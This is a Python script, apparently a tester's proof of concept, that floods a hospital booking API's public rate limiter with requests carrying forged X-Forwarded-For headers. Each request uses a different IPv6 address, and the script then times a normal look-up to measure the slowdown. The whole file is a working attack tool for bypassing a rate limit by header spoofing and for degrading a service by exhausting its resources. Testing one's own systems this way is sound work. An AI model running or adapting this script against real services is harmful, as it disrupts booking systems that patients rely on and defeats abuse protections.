#!/usr/bin/env python3
"""Fills the public booking rate limiter with distinct client addresses (forged X-Forwarded-For, which is what
a caller controls when the backend or the web app is reached without Caddy in front, and what an IPv6 /64 gives
anyone even with Caddy) and times a normal look-up as the map grows.
  python3 -I limiter_flood.py <base> <count> [threads]"""
import http.client, sys, threading, time, urllib.parse
base = urllib.parse.urlparse(sys.argv[1]); total = int(sys.argv[2]); threads = int(sys.argv[3]) if len(sys.argv) > 3 else 4
body = b'{"phone":"9876543210"}'; path = "/api/public/hospitals/PHC/bookings/NOPE/lookup"
counter = iter(range(total)); lock = threading.Lock(); codes = {}
def worker(tid):
    c = http.client.HTTPConnection(base.hostname, base.port, timeout=60)
    while True:
        with lock:
            n = next(counter, None)
        if n is None: return
        ip = f"2001:db8:{tid:x}:{(n >> 16) & 0xffff:x}:{n & 0xffff:x}::1"
        try:
            c.request("POST", path, body, {"Content-Type": "application/json", "X-Forwarded-For": ip})
            r = c.getresponse(); r.read()
            with lock: codes[r.status] = codes.get(r.status, 0) + 1
        except Exception as e:
            c = http.client.HTTPConnection(base.hostname, base.port, timeout=60)
def probe():
    c = http.client.HTTPConnection(base.hostname, base.port, timeout=120); t = time.time()
    c.request("POST", path, body, {"Content-Type": "application/json", "X-Forwarded-For": "198.51.100.7"}); r = c.getresponse(); r.read()
    return r.status, time.time() - t
t0 = time.time()
ts = [threading.Thread(target=worker, args=(i,)) for i in range(threads)]
[t.start() for t in ts]; [t.join() for t in ts]
el = time.time() - t0
print(f"sent {total} in {el:.1f}s ({total/el:.0f}/s) codes={codes}; one more look-up: {probe()}")
